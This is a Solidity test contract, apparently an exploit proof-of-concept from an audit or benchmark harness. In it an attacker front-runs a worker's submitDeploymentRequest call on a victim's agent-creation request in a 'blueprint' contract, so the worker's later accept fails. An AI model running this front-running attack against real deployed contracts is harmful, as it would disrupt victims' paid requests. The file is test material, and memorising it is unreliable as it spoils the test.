// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_213_L02_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xBAD);
    address constant WORKER = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _attacker(ATTACKER);

        _setupPayment();

        bytes32 projA = keccak256("projA");
        bytes32 projB = keccak256("projB");
        bytes32 reqA = _createRequest(projA);
        bytes32 reqB = _createRequest(projB);

        vm.prank(WORKER);
        bool okBefore = _probe(
            "workerAccept",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projA, reqA)
        );
        assertTrue(okBefore, "before probe failed");

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(projB, reqB);

        vm.prank(WORKER);
        bool okAfter = _probe(
            "workerAccept",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projB, reqB)
        );
        assertFalse(okAfter, "after probe succeeded");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createRequest(bytes32 proj) private returns (bytes32) {
        vm.prank(VICTIM);
        return blueprint.createAgentWithToken(
            proj,
            "base64Proposal",
            address(0),
            "serverURL",
            address(mockToken)
        );
    }
}
